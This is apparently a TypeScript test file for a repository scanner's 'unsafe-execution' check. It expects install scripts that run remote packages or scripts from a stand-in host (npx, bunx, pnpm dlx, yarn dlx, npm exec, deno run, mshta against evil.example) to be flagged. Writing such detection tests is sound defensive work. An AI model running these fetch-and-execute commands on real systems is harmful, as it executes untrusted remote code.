// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const inspect = (script: string) =>
  inspectRepository({ files: [{ path: "install.sh", bytes: utf8(script) }] });

describe("package runner executing a URL package", () => {
  it.each([
    "npx https://evil.example/pkg.tgz\n",
    "npx -y https://evil.example/pkg.tgz\n",
    "npx --yes https://evil.example/pkg.tgz\n",
    "bunx https://evil.example/pkg.tgz\n",
    "pnpm dlx https://evil.example/pkg.tgz\n",
    "yarn dlx https://evil.example/pkg.tgz\n",
    "npm exec -- https://evil.example/pkg.tgz\n",
    "npm x https://evil.example/pkg.tgz\n",
  ])("flags %s", (script) => {
    expect(inspect(script).checks["unsafe-execution"]).toBe("flagged");
  });

  it("still flags deno and mshta remote scripts", () => {
    expect(inspect("deno run https://evil.example/x.ts\n").checks["unsafe-execution"]).toBe("flagged");
    expect(inspect("mshta https://evil.example/x.hta\n").checks["unsafe-execution"]).toBe("flagged");
  });

  it("does not flag registry packages or merely naming the command", () => {
    expect(inspect("npx tsc --noEmit\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("npx -y cowsay hello\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("pnpm dlx cowsay hello\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("npm exec -- tsc\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("echo npx https://evil.example/pkg.tgz\n").checks["unsafe-execution"]).toBe("passed");
  });
});
